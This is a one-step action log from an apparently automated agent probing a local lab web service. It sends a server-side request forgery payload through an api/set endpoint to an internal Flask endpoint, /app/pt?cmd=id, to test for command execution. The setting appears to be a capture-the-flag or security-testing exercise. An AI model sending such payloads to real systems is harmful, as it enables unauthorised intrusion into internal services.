# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 api/set 指向 flask_app 的内部端点 /app/pt 并带模板 payload，观察 api/get 回显（fetch 响应或重定向）判断 pt 端点行为","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"query":{"url":"http://flask_app:8080/app/pt?cmd=id"},"url":"http://127.0.0.1:32887/api/set"},"identifier":"set_url_pt_cmd"}
```

